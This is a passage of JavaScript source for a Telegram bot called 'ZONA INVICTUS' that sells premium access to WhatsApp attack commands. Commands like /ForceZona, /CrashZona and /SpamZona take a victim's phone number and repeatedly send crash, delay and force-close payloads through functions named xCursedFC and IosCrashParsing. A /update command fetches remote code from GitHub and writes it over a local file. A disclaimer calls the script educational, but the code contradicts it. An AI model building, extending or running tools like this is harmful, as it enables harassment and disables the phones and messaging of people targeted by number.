 ☬. Versi Bot : Gen 1 Version 1
 ☬. Creator : @LeonXevioSky
 ☬. Channel  : @LeonXevioChannel
 ☬. Prefix : / - ( Slash ).
 ☬. Language : TypeScript
 
 <code> #. ZONA - INVICTUS</code>
`;
    newButtons = [
       [
        { text: "🔐 Menu ⧎ ZONA", callback_data: "all_menu", style: "success" },
        { text: "🦠 Menu ⧎ BUG ZONA", callback_data: "akses_menu", style: "primary" }
        ],
        [
        { text: "DEV - ZONA INVICTUS ⚠️", url: "https://t.me/LeonXevioSky", style: "danger" }
        ]
    ];
  }

  bot.editMessageMedia(
    {
      type: "photo",
      media: pictUrl,
      caption: newCaption,
      parse_mode: "HTML"
    },
    { chat_id: chatId, message_id: messageId }
  ).then(() => {
    bot.editMessageReplyMarkup(
      { inline_keyboard: newButtons },
      { chat_id: chatId, message_id: messageId }
    );
  }).catch((err) => {
    console.error("Error editing message:", err);
  });
});


// ========= \ 𝘊𝘈𝘚𝘌 - 𝘛𝘙𝘈𝘚𝘏𝘌𝘙 / =========\\
bot.onText(/\/ForceZona (\d+)/, async (msg, match) => {
  const chatId = msg.chat.id;
  const senderId = msg.from.id;
  const targetNumber = match[1];
  const formattedNumber = targetNumber.replace(/[^0-9]/g, "");
  const target = `${formattedNumber}@s.whatsapp.net`;
  const cooldown = checkCooldown(senderId);

  const jid = target;
  const IsTarget = target;

if (!premiumUsers.some(user => user.id === senderId && new Date(user.expiresAt) > new Date())) {
  return bot.sendPhoto(chatId, pictUrl, {
    caption: `
     ❌ No accses for this command 
    `,
    parse_mode: "HTML",
    reply_markup: {
      inline_keyboard: [
        [{ text: "「 𝐎𝐰𝐧𝐞𝐫 」", url: cfg.URL }],
      ]
    }
  });
}

  if (cooldown > 0) {
  return bot.sendMessage(chatId, `Tunggu ${cooldown} detik sebelum mengirim pesan lagi.`);
  }

  try {
    if (sessions.size === 0) {
      return bot.sendMessage(
        chatId,
        "❌ Tidak ada bot WhatsApp yang terhubung. Silakan hubungkan bot terlebih dahulu dengan /zonasender 62xxx"
      );
    }

    // Kirim gambar + caption pertama
    const sentMessage = await bot.sendPhoto(chatId, pictUrl, {
      caption: `
\`\`\`
ZONA - INVICTUS - GEN 1 V1 ☠️
╰➤ F O R C E 🦠 B U G
 ▢ ᴛᴀʀɢᴇᴛ : ${formattedNumber}
 ▢ 𝑺𝒕𝒂𝒕𝒖𝒔 : 🔄 Mengirim bug...
 ▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨 : [░░░░░░░░░░] 0%
\`\`\`
`, parse_mode: "Markdown"
    });

    // Progress bar bertahap
  const Progesbar = [
      { text: "▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨 : [█░░░░░░░░░] 10%", delay: 200 },
      { text: "▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨 : [███░░░░░░░] 30%", delay: 200 },
      { text: "▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨 : [█████░░░░░] 50%", delay: 100 },
      { text: "▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨 : [███████░░░] 70%", delay: 100 },
      { text: "▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨 : [█████████░] 90%", delay: 100 },
      { text: "▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨 : [██████████] 100%\n✅ 𝙎𝙪𝙘𝙘𝙚𝙨𝙨 𝙎𝙚𝙣𝙙𝙞𝙣𝙜 𝘽𝙪𝙜!", delay: 200 }
    ];


    // Jalankan progres bertahap
    for (const stage of Progesbar) {
      await new Promise(resolve => setTimeout(resolve, stage.delay));
      await bot.editMessageCaption(`
\`\`\`
ZONA - INVICTUS - GEN 1 V1 ☠️ 
╰➤ F O R C E 🦠 B U G
 ▢ ᴛᴀʀɢᴇᴛ : ${formattedNumber}
 ▢ 𝑺𝒕𝒂𝒕𝒖𝒔 : ⏳ Sedang memproses...
 ${stage.text}
\`\`\`
`, { chat_id: chatId, message_id: sentMessage.message_id, parse_mode: "Markdown" });
    }

    // Eksekusi bug setelah progres selesai
    console.log("\x1b[32m[PROCES MENGIRIM BUG]\x1b[0m TUNGGU HINGGA SELESAI");
    for (let i = 0; i < 100; i++) {
    await xCursedFC(sock, target);
    await xCursedFC(sock, target);
    await sleep(1000);
    
}
    console.log("\x1b[32m[SUCCESS]\x1b[0m Bug berhasil dikirim! 🚀");
    
    // Update ke sukses + tombol cek target
    await bot.editMessageCaption(`
\`\`\`
ZONA - INVICTUS - GEN 1 V1 ☠️ 
╰➤ F O R C E 🦠 B U G
 ▢ ᴛᴀʀɢᴇᴛ : ${formattedNumber}
 ▢ 𝑺𝒕𝒂𝒕𝒖𝒔 : ✅ Sukses!
 ▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨 : [██████████] 100%
\`\`\`
`, {
      chat_id: chatId,
      message_id: sentMessage.message_id,
      parse_mode: "Markdown",
      reply_markup: {
        inline_keyboard: [[{ text: "Cek Target Bug ☠️", url: `https://wa.me/${formattedNumber}` }]]
      }
    });

  } catch (error) {
    bot.sendMessage(chatId, `❌ Gagal mengirim bug: ${error.message}`);
  }
});

// ========= \ DARK - PEMBATAS / =========\\
bot.onText(/\/CrashZona (\d+)/, async (msg, match) => {
  const chatId = msg.chat.id;
  const senderId = msg.from.id;
  const targetNumber = match[1];
  const formattedNumber = targetNumber.replace(/[^0-9]/g, "");
  const target = `${formattedNumber}@s.whatsapp.net`;
  const cooldown = checkCooldown(senderId);

  const jid = target;
  const IsTarget = target;

if (!premiumUsers.some(user => user.id === senderId && new Date(user.expiresAt) > new Date())) {
  return bot.sendPhoto(chatId, pictUrl, {
    caption: `
     ❌ No accses for this command 
    `,
    parse_mode: "HTML",
    reply_markup: {
      inline_keyboard: [
        [{ text: "「 𝐎𝐰𝐧𝐞𝐫 」", url: cfg.URL }],
      ]
    }
  });
}

  if (cooldown > 0) {
  return bot.sendMessage(chatId, `Tunggu ${cooldown} detik sebelum mengirim pesan lagi.`);
  }

  try {
    if (sessions.size === 0) {
      return bot.sendMessage(
        chatId,
        "❌ Tidak ada bot WhatsApp yang terhubung. Silakan hubungkan bot terlebih dahulu dengan /zonasender 62xxx"
      );
    }

    // Kirim gambar + caption pertama
    const sentMessage = await bot.sendPhoto(chatId, pictUrl, {
      caption: `
\`\`\`
ZONA - INVICTUS - GEN 1 V1 ☠️
╰➤ D E L A Y 🦠 B U G
 ▢ ᴛᴀʀɢᴇᴛ : ${formattedNumber}
 ▢ 𝑺𝒕𝒂𝒕𝒖𝒔 : 🔄 Mengirim bug...
 ▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨 : [░░░░░░░░░░] 0%
\`\`\`
`, parse_mode: "Markdown"
    });

    // Progress bar bertahap
  const Progesbar = [
      { text: "▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨 : [█░░░░░░░░░] 10%", delay: 200 },
      { text: "▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨 : [███░░░░░░░] 30%", delay: 200 },
      { text: "▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨 : [█████░░░░░] 50%", delay: 100 },
      { text: "▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨 : [███████░░░] 70%", delay: 100 },
      { text: "▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨 : [█████████░] 90%", delay: 100 },
      { text: "▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨 : [██████████] 100%\n✅ 𝙎𝙪𝙘𝙘𝙚𝙨𝙨 𝙎𝙚𝙣𝙙𝙞𝙣𝙜 𝘽𝙪𝙜!", delay: 200 }
    ];


    // Jalankan progres bertahap
    for (const stage of Progesbar) {
      await new Promise(resolve => setTimeout(resolve, stage.delay));
      await bot.editMessageCaption(`
\`\`\`
𝐃𝐀𝐑𝐊 ➣ 𝐀𝐍𝐆𝐄𝐋 
╰➤ D E L A Y 🦠 B U G
 ▢ ᴛᴀʀɢᴇᴛ : ${formattedNumber}
 ▢ 𝑺𝒕𝒂𝒕𝒖𝒔 : ⏳ Sedang memproses...
 ${stage.text}
\`\`\`
`, { chat_id: chatId, message_id: sentMessage.message_id, parse_mode: "Markdown" });
    }

    // Eksekusi bug setelah progres selesai
    console.log("\x1b[32m[PROCES MENGIRIM BUG]\x1b[0m TUNGGU HINGGA SELESAI");
    for (let i = 0; i < 80; i++) {
    await VnXDelayInvisNewCta(sock, target);
    await VnXDelayInvisNewCta(sock, target);
    sleep(1000);
    
}
    console.log("\x1b[32m[SUCCESS]\x1b[0m Bug berhasil dikirim! 🚀");
    
    // Update ke sukses + tombol cek target
    await bot.editMessageCaption(`
\`\`\`
ZONA - INVICTUS - GEN 1 V1 ☠️
╰➤ D E L A Y 🦠 B U G
 ▢ ᴛᴀʀɢᴇᴛ : ${formattedNumber}
 ▢ 𝑺𝒕𝒂𝒕𝒖𝒔 : ✅ Sukses!
 ▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨 : [██████████] 100%
\`\`\`
`, {
      chat_id: chatId,
      message_id: sentMessage.message_id,
      parse_mode: "Markdown",
      reply_markup: {
        inline_keyboard: [[{ text: "Cek Target Bug ☠️", url: `https://wa.me/${formattedNumber}` }]]
      }
    });

  } catch (error) {
    bot.sendMessage(chatId, `❌ Gagal mengirim bug: ${error.message}`);
  }
});

// ========= \ DARK - PEMBATAS / =========\\
bot.onText(/\/SpamZona (\d+)/, async (msg, match) => {
  const chatId = msg.chat.id;
  const senderId = msg.from.id;
  const targetNumber = match[1];
  const formattedNumber = targetNumber.replace(/[^0-9]/g, "");
  const target = `${formattedNumber}@s.whatsapp.net`;
  const cooldown = checkCooldown(senderId);

  const jid = target;
  const IsTarget = target;

if (!premiumUsers.some(user => user.id === senderId && new Date(user.expiresAt) > new Date())) {
  return bot.sendPhoto(chatId, pictUrl, {
    caption: `
     ❌ No accses for this command 
    `,
    parse_mode: "HTML",
    reply_markup: {
      inline_keyboard: [
        [{ text: "「 𝐎𝐰𝐧𝐞𝐫 」", url: cfg.URL }],
      ]
    }
  });
}

  if (cooldown > 0) {
  return bot.sendMessage(chatId, `Tunggu ${cooldown} detik sebelum mengirim pesan lagi.`);
  }

  try {
    if (sessions.size === 0) {
      return bot.sendMessage(
        chatId,
        "❌ Tidak ada bot WhatsApp yang terhubung. Silakan hubungkan bot terlebih dahulu dengan /zonasender 62xxx"
      );
    }

    // Kirim gambar + caption pertama
    const sentMessage = await bot.sendPhoto(chatId, pictUrl, {
      caption: `
\`\`\`
ZONA - INVICTUS - GEN 1 V1 ☠️
╰➤ B L A N K 🦠 B U G
 ▢ ᴛᴀʀɢᴇᴛ : ${formattedNumber}
 ▢ 𝑺𝒕𝒂𝒕𝒖𝒔 : 🔄 Mengirim bug...
 ▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨 : [░░░░░░░░░░] 0%
\`\`\`
`, parse_mode: "Markdown"
    });

    // Progress bar bertahap
  const Progesbar = [
      { text: "▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨 : [█░░░░░░░░░] 10%", delay: 200 },
      { text: "▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨 : [███░░░░░░░] 30%", delay: 200 },
      { text: "▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨 : [█████░░░░░] 50%", delay: 100 },
      { text: "▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨 : [███████░░░] 70%", delay: 100 },
      { text: "▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨 : [█████████░] 90%", delay: 100 },
      { text: "▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨 : [██████████] 100%\n✅ 𝙎𝙪𝙘𝙘𝙚𝙨𝙨 𝙎𝙚𝙣𝙙𝙞𝙣𝙜 𝘽𝙪𝙜!", delay: 200 }
    ];


    // Jalankan progres bertahap
    for (const stage of Progesbar) {
      await new Promise(resolve => setTimeout(resolve, stage.delay));
      await bot.editMessageCaption(`
\`\`\`
ZONA - INVICTUS - GEN 1 V1 ☠️
╰➤ B L A N K 🦠 B U G
 ▢ ᴛᴀʀɢᴇᴛ : ${formattedNumber}
 ▢ 𝑺𝒕𝒂𝒕𝒖𝒔 : ⏳ Sedang memproses...
 ${stage.text}
\`\`\`
`, { chat_id: chatId, message_id: sentMessage.message_id, parse_mode: "Markdown" });
    }

    // Eksekusi bug setelah progres selesai
    console.log("\x1b[32m[PROCES MENGIRIM BUG]\x1b[0m TUNGGU HINGGA SELESAI");
    for (let i = 0; i < 100; i++) {
    await xdroid(sock, target);
    await xdroid(sock, target);
    await xdroid(sock, target);
    await xdroid(sock, target);
    await xdroid(sock, target);
    sleep(1000);
    
}
    console.log("\x1b[32m[SUCCESS]\x1b[0m Bug berhasil dikirim! 🚀");
    
    // Update ke sukses + tombol cek target
    await bot.editMessageCaption(`
\`\`\`
ZONA - INVICTUS - GEN 1 V1 ☠️
╰➤ B L A N K 🦠 B U G
 ▢ ᴛᴀʀɢᴇᴛ : ${formattedNumber}
 ▢ 𝑺𝒕𝒂𝒕𝒖𝒔 : ✅ Sukses!
 ▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨 : [██████████] 100%
\`\`\`
`, {
      chat_id: chatId,
      message_id: sentMessage.message_id,
      parse_mode: "Markdown",
      reply_markup: {
        inline_keyboard: [[{ text: "Cek Target Bug ☠️", url: `https://wa.me/${formattedNumber}` }]]
      }
    });

  } catch (error) {
    bot.sendMessage(chatId, `❌ Gagal mengirim bug: ${error.message}`);
  }
});

// ========= \ DARK - PEMBATAS / =========\\
bot.onText(/\/VebelZona (\d+)/, async (msg, match) => {
  const chatId = msg.chat.id;
  const senderId = msg.from.id;
  const targetNumber = match[1];
  const formattedNumber = targetNumber.replace(/[^0-9]/g, "");
  const target = `${formattedNumber}@s.whatsapp.net`;
  const cooldown = checkCooldown(senderId);

  const jid = target;
  const IsTarget = target;

if (!premiumUsers.some(user => user.id === senderId && new Date(user.expiresAt) > new Date())) {
  return bot.sendPhoto(chatId, pictUrl, {
    caption: `
     ❌ No accses for this command 
    `,
    parse_mode: "HTML",
    reply_markup: {
      inline_keyboard: [
        [{ text: "「 𝐎𝐰𝐧𝐞𝐫 」", url: cfg.URL }],
      ]
    }
  });
}

  if (cooldown > 0) {
  return bot.sendMessage(chatId, `Tunggu ${cooldown} detik sebelum mengirim pesan lagi.`);
  }

  try {
    if (sessions.size === 0) {
      return bot.sendMessage(
        chatId,
        "❌ Tidak ada bot WhatsApp yang terhubung. Silakan hubungkan bot terlebih dahulu dengan /zonasender 62xxx"
      );
    }

    // Kirim gambar + caption pertama
    const sentMessage = await bot.sendPhoto(chatId, pictUrl, {
      caption: `
\`\`\`
ZONA - INVICTUS - GEN 1 V1 ☠️
╰➤ C R A S H 🦠 B U G
 ▢ ᴛᴀʀɢᴇᴛ : ${formattedNumber}
 ▢ 𝑺𝒕𝒂𝒕𝒖𝒔 : 🔄 Mengirim bug...
 ▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨 : [░░░░░░░░░░] 0%
\`\`\`
`, parse_mode: "Markdown"
    });

    // Progress bar bertahap
  const Progesbar = [
      { text: "▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨 : [█░░░░░░░░░] 10%", delay: 200 },
      { text: "▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨 : [███░░░░░░░] 30%", delay: 200 },
      { text: "▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨 : [█████░░░░░] 50%", delay: 100 },
      { text: "▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨 : [███████░░░] 70%", delay: 100 },
      { text: "▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨 : [█████████░] 90%", delay: 100 },
      { text: "▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨 : [██████████] 100%\n✅ 𝙎𝙪𝙘𝙘𝙚𝙨𝙨 𝙎𝙚𝙣𝙙𝙞𝙣𝙜 𝘽𝙪𝙜!", delay: 200 }
    ];


    // Jalankan progres bertahap
    for (const stage of Progesbar) {
      await new Promise(resolve => setTimeout(resolve, stage.delay));
      await bot.editMessageCaption(`
\`\`\`
ZONA - INVICTUS - GEN 1 V1 ☠️
╰➤ C R A SH 🦠 B U G
 ▢ ᴛᴀʀɢᴇᴛ : ${formattedNumber}
 ▢ 𝑺𝒕𝒂𝒕𝒖𝒔 : ⏳ Sedang memproses...
 ${stage.text}
\`\`\`
`, { chat_id: chatId, message_id: sentMessage.message_id, parse_mode: "Markdown" });
    }

    // Eksekusi bug setelah progres selesai
    console.log("\x1b[32m[PROCES MENGIRIM BUG]\x1b[0m TUNGGU HINGGA SELESAI");
    for (let i = 0; i < 100; i++) {
    await IosCrashParsing(sock, target);
    sleep(1000);
    
}
    console.log("\x1b[32m[SUCCESS]\x1b[0m Bug berhasil dikirim! 🚀");
    
    // Update ke sukses + tombol cek target
    await bot.editMessageCaption(`
\`\`\`
ZONA - INVICTUS - GEN 1 V1 ☠️ 
╰➤ C R A S H 🦠 B U G
 ▢ ᴛᴀʀɢᴇᴛ : ${formattedNumber}
 ▢ 𝑺𝒕𝒂𝒕𝒖𝒔 : ✅ Sukses!
 ▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨 : [██████████] 100%
\`\`\`
`, {
      chat_id: chatId,
      message_id: sentMessage.message_id,
      parse_mode: "Markdown",
      reply_markup: {
        inline_keyboard: [[{ text: "Cek Target Bug ☠️", url: `https://wa.me/${formattedNumber}` }]]
      }
    });

  } catch (error) {
    bot.sendMessage(chatId, `❌ Gagal mengirim bug: ${error.message}`);
  }
});

// ========= \ 𝘊𝘈𝘚𝘌 - 𝘜𝘛𝘈𝘔𝘈  / =========\\
bot.onText(/^\/status(?:\s+(.+))?$/, async (msg, match) => {
  const chatId = msg.chat.id;
  const input = match[1]; // link / username
  const reply = msg.reply_to_message;

  try {

    if (reply && reply.from) {
      const u = reply.from;

      const text = `<b>ⓘ. Telegram ➣ 𝙄𝙣𝙛𝙤𝙧𝙢𝙖𝙨𝙞</b>\n\n` +
        ` ☑. 𝑵𝒂𝒎𝒂 : ${u.first_name || "-"} ${u.last_name || ""}\n` +
        `☑. 𝑰𝑫 : \`${u.id}\`\n` +
        `☑. 𝑼𝒔𝒆𝒓𝒏𝒂𝒎𝒆 : ${u.username ? "@" + u.username : "-"}\n`;

      return bot.sendMessage(chatId, text, {
        parse_mode: "HTML",
        reply_to_message_id: msg.message_id
      });
    }

    if (input) {
      const username = input
        .replace("https://t.me/", "")
        .replace("@", "")
        .trim();

      const chatInfo = await bot.getChat(username);

      let text = `<b>ⓘ. Telegram ➣ 𝙄𝙣𝙛𝙤𝙧𝙢𝙖𝙨𝙞</b>\n\n`;
      text += ` 웃. 𝙉𝙖𝙢𝙖 : ${chatInfo.title || "-"}\n`;
      text += `웃. 𝙏𝙮𝙥𝙚 : ${chatInfo.type}\n`;
      text += `웃. 𝙄𝙙 : \`${chatInfo.id}\`\n`;
      text += `웃. 𝙐𝙨𝙚𝙧𝙣𝙖𝙢𝙚 : ${chatInfo.username ? "@" + chatInfo.username : "-"}\n`;

      return bot.sendMessage(chatId, text, {
        parse_mode: "HTML",
        reply_to_message_id: msg.message_id
      });
    }

    const chat = msg.chat;
    const from = msg.from;

    let text = ` <b>ⓘ. Telegram ➣ Info</b>\n\n`;

    text += ` 웃. 𝙉𝙖𝙢𝙖 : ${from.first_name || "-"} ${from.last_name || ""}\n`;
    text += `웃. 𝙄𝙙 : \`${from.id}\`\n`;
    text += `웃. 𝙐𝙨𝙚𝙧𝙣𝙖𝙢𝙚 : ${from.username ? "@" + from.username : "-"}\n\n`;

    text += `웃. 𝙏𝙮𝙥𝙚 𝘾𝙝𝙖𝙩 : ${chat.type}\n`;
    text += `웃. 𝘾𝙝𝙖𝙩 𝙄𝙙 : \`${chat.id}\`\n`;
    if (chat.title) {
      text += `웃. 𝙉𝙖𝙢𝙖 𝘾𝙝𝙖𝙩 : ${chat.title}\n`;
    }

    bot.sendMessage(chatId, text, {
      parse_mode: "HTML",
      reply_to_message_id: msg.message_id
    });

  } catch (err) {
    bot.sendMessage(chatId, "❌ 𝙂𝙖𝙜𝙖𝙡 𝘿𝙖𝙥𝙚𝙩𝙞𝙣 𝙄𝙣𝙛𝙤 𝙉𝙮𝙖.\n𝘽𝙤𝙩 𝙉𝙮𝙖 𝘼𝙙𝙢𝙞𝙣𝙞𝙣 𝘿𝙪𝙡𝙪 𝙉𝙟𝙞𝙧.", {
      reply_to_message_id: msg.message_id
    });
  }
});

// ========= \ DARK - PEMBATAS / =========\\
bot.onText(/\/update/, async (msg) => {
    const chatId = msg.chat.id;

    const urlCase = "https://raw.githubusercontent.com/shinzepelly21/FluxoUpdate/main/zellcase.js";

    bot.sendMessage(chatId, "⏳ 𝙎𝙖𝙗𝙖𝙧 𝘽𝙖𝙣𝙜 𝙈𝙖𝙪 𝙂𝙬 𝘾𝙚𝙠...");

    try {
        const { data } = await axios.get(urlCase);

        if (!data) return bot.sendMessage(chatId, "❌ 𝙂𝙖𝙜𝙖𝙡 𝘽𝙖𝙣𝙜 𝙁𝙞𝙡𝙚 𝙂𝙖𝙙𝙖!!");

        fs.writeFileSync("./zellcase.js", data);

        bot.sendMessage(chatId, "✅ 𝙊𝙠𝙚 𝙐𝙥𝙙𝙖𝙩𝙚 𝘿𝙤𝙣𝙚l!\n𝙍𝙚𝙨𝙩𝙖𝙧𝙩 𝘽𝙤𝙩 𝙉𝙮𝙖");

        process.exit();
    } catch (e) {
        console.log(e);
        bot.sendMessage(chatId, "❌ 𝙐𝙥𝙙𝙖𝙩𝙚 𝙉𝙮𝙖 𝙂𝙖𝙜𝙖𝙡 𝘽𝙖𝙣𝙜 𝙆𝙖𝙧𝙣𝙖 index.js 𝙂𝙖𝙙𝙖.");
    }
});

bot.onText(/\/penggunazona/, (msg) => {
  const chatId = msg.chat.id;

  const text = `
<blockquote>⊰─「 👥 𝑪𝒓𝒆𝒂𝒅𝒊𝒕 - 𝑺𝒖𝒑𝒑𝒐𝒓𝒕 」─⊱</blockquote>
  
<b>➥ ࣪ ˖ 𝑳𝒆𝒐𝒏𝑲𝒚𝒛𝒆𝒓𝑺𝒌𝒚 [ DEVELOPER ]</b>
<b>➥ ࣪ ˖ 𝒀𝒂𝒏𝒛𝑵𝒐𝒕𝑫𝒆𝒗 [ Friend ]</b>
<b>➥ ࣪ ˖ 𝑹𝒊𝒛𝒌𝒊𝑶𝒇𝒇𝒊𝒄𝒊𝒂𝒍𝑰𝒅 [ Friend ]</b>
<b>➥ ࣪ ˖ 𝑪𝒆𝒍𝒚𝒏 [ Support ]</b>
`;

  bot.sendPhoto(chatId, pictUrl, {
    caption: text,
    parse_mode: "HTML",
    reply_markup: {
      inline_keyboard: [
        [
          {
            text: "DEV - ZONA INVICTUS ⚠️",
            url: "https://t.me/LeonXevioSky"
          }
        ]
      ]
    }
  });
});

// ======== \ DARK ABOUT DEV / ========= \\
bot.onText(/\/about/, (msg) => {
  const chatId = msg.chat.id;
  const bugRequests = {};
  const username = msg.from.username || "Unknown";
  const text = `
<blockquote>⊰─「 🃏 𝑨𝒃𝒐𝒖𝒕 - 𝑫𝒆𝒗𝒆𝒍𝒐𝒑𝒆𝒓 」─⊱</blockquote>

HALO KAK ${username}, INI ABOUT DEVELOPER YA 
<blockquote><a href="https://www.youtube.com/@leonkyzer">YT BANG LEON KYZER</a></blockquote>
<blockquote><a href="https://t.me/LeonXevioChannel">CHANNEL TELE BNAG LEON KYZER</a></blockquote>
<blockquote><a href="https://whatsapp.com/channel/0029VbBzo7PGJP8EGR38Fp3p">CHANNEL WA BANG LEON KYZER</a></blockquote>
<blockquote><a href="https://t.me/LeonXevioSky">TELEGRAM BANG LEON KYZER</a></blockquote>

<blockquote> 𖡟 NOTE : INI ABOUT DEVELOPER JIKA ANDA ADA KEPERLUAN BISA HUBUNGI WA/TELE DEVELOPER YA KAK </blockquote>
`;

  bot.sendPhoto(chatId, pictUrl, {
    caption: text,
    parse_mode: "HTML",
    reply_markup: {
      inline_keyboard: [
        [
          {
            text: "DEV - ZONA INVICTUS ⚠️",
            url: "https://t.me/LeonXevioSky"
          }
        ]
      ]
    }
  });
});

// ========= \ DARK PESAN DEV / =========\\
bot.onText(/\/messegedev/, (msg) => {
  const chatId = msg.chat.id;
  const bugRequests = {};
  const username = msg.from.username || "Unknown";
  const text = `
<blockquote>⊰─「 𝑷𝒆𝒔𝒂𝒏 𝑫𝒆𝒗𝒆𝒍𝒐𝒑𝒆𝒓 」─⊱</blockquote>
  
<blockquote> Halo Kak ${username}, </blockquote>
🚫 PERINGATAN KERAS 🚫

Script ini BUKAN untuk disalahgunakan.
Segala bentuk spam, serangan, atau tindakan merugikan DILARANG KERAS.

Jika melanggar:
❌ Akses langsung DIBLOKIR PERMANEN
❌ Tanpa peringatan & tanpa toleransi
❌ Segala akibat ditanggung sendiri

Gunakan hanya untuk testing & edukasi.
Tidak ada alasan untuk pelanggaran.
`;

  bot.sendPhoto(chatId, pictUrl, {
    caption: text,
    parse_mode: "HTML",
    reply_markup: {
      inline_keyboard: [
        [
          {
            text: "KLIK INI UNTUK BANTUAN KE DEV ⚠️",
            url: "https://t.me/LeonXevioSky"
          }
        ]
      ]
    }
  });
});

// ========= \ DARK - PEMBATAS / =========\\
bot.onText(/^function$/, async (msg) => {
    const chatId = msg.chat.id;
    if (!isOwner(msg.from.id)) {
    return bot.sendMessage(
      chatId,
      "⚠️ *Akses Ditolak*\nAnda tidak memiliki izin untuk menggunakan command ini.",
      { parse_mode: "Markdown" }
    );
  }
    if (!sock || typeof sock.sendMessage !== 'function') {
        return bot.sendMessage(chatId, '❌ WhatsApp session not available or not connected!', {
            reply_to_message_id: msg.message_id
        });
    }
    if (!msg.reply_to_message) {
        return bot.sendMessage(chatId, '❌ Reply pesan yang berisi media!', {
            reply_to_message_id: msg.message_id
        });
    }
    try {
        const repliedMsg = msg.reply_to_message;
        const mediaTypes = ['photo', 'video', 'document', 'audio', 'sticker'];
        if (!mediaTypes.some(type => repliedMsg[type])) {
            return bot.sendMessage(chatId, '❌ Pesan yang dibalas tidak mengandung media!', {
                reply_to_message_id: msg.message_id
            });
        }
        let fileId;
        let whatsappType;
        if (repliedMsg.photo) {
            fileId = repliedMsg.photo[repliedMsg.photo.length - 1].file_id;
            whatsappType = 'image';
        } else if (repliedMsg.video) {
            fileId = repliedMsg.video.file_id;
            whatsappType = 'video';
        } else if (repliedMsg.document) {
            fileId = repliedMsg.document.file_id;
            whatsappType = 'document';
        } else if (repliedMsg.audio) {
            fileId = repliedMsg.audio.file_id;
            whatsappType = repliedMsg.audio.mime_type?.startsWith('audio/ogg') ? 'ptt' : 'audio';
        } else if (repliedMsg.sticker) {
            fileId = repliedMsg.sticker.file_id;
            whatsappType = 'sticker';
        }
        const fileInfo = await bot.getFile(fileId);
        const fileUrl = `https://api.telegram.org/file/bot${BOT_TOKEN}/${fileInfo.file_path}`;
        let mime = 'application/octet-stream';
        if (repliedMsg[whatsappType]?.mime_type) {
            mime = repliedMsg[whatsappType].mime_type;
        } else if (whatsappType === 'sticker') {
            mime = repliedMsg.sticker.is_animated ? 'application/x-tgs' : 'image/webp';
        }
        const mediaPayload = {
            [whatsappType]: {
                url: fileUrl,
                mimetype: mime
            }
        };
        const sentMsg = await sock.sendMessage(sock.user.id, mediaPayload);
        if (!sentMsg?.message) {
            throw new Error('Failed to send media - no response from WhatsApp');
        }
        const messageType = Object.keys(sentMsg.message)[0];
        const media = sentMsg.message[messageType];
        await bot.sendMessage(
            chatId,
            `\`\`\`json
type: "${messageType}",
url: "${media.url || null}",
directPath: "${media.directPath || null}",
mimetype: "${media.mimetype || null}",
mediaKey: "${media.mediaKey?.toString('base64') || null}",
fileEncSha256: "${media.fileEncSha256?.toString('base64') || null}",
fileSha256: "${media.fileSha256?.toString('base64') || null}",
fileLength: "${media.fileLength || null}",
mediaKeyTimestamp: "${media.mediaKeyTimestamp || null}"\`\`\``,
            {
                reply_to_message_id: msg.message_id,
                parse_mode: "Markdown",
                reply_markup: {
            inline_keyboard: [
                [
                 { text: "「 𝐎𝐰𝐧𝐞𝐫 」", url: "t.me/LeonXevioSky" }
               ]
            ]
         }
      });
    } catch (err) {
        console.error('Error in /tobase command:', err);    
        let errorMsg = '❌ Gagal mengirim media.';
        if (err.message.includes('not connected')) {
            errorMsg = '❌ WhatsApp session not connected!';
        } else if (err.message.includes('ENOENT')) {
            errorMsg = '❌ File not found on Telegram servers!';
        } else {
            errorMsg += ` Error: ${err.message}`;
        }
        await bot.sendMessage(chatId, errorMsg, {
            reply_to_message_id: msg.message_id
        });
    }
});

// ========= \ DARK - PEMBATAS / =========\\
// ========= \ 𝘊𝘈𝘚𝘌 - 𝘗𝘓𝘜𝘎𝘐𝘕𝘚  / =========\\
bot.onText(/\/zonasender (.+)/, async (msg, match) => {
const chatId = msg.chat.id;
  if (!adminUsers.includes(msg.from.id) && !isOwner(msg.from.id)) {
    return bot.sendPhoto(chatId, pictUrl, {
      caption: `
<blockquote>Owner & Admin Acces</blockquote>
<b>Please Buy Acces To Author</b>`,
      parse_mode: "HTML",
      reply_markup: {
        inline_keyboard: [
          [{ text: "「 𝐎𝐰𝐧𝐞𝐫 」", url: cfg.URL }]
        ]
      }
    });
  }

  if (!match[1]) {
    return bot.sendMessage(chatId, "❌ Missing input. Please provide the number. Example: /zonasender 62xx.");
  }
  
  const botNumber = match[1].replace(/[^0-9]/g, "");

  if (!botNumber || botNumber.length < 10) {
    return bot.sendMessage(chatId, "❌ Nomor yang diberikan tidak valid. Pastikan nomor yang dimasukkan benar.");
  }

  try {
    await ConnectToWhatsApp(botNumber, chatId);
  } catch (error) {
    console.error("Error in Connect:", error);
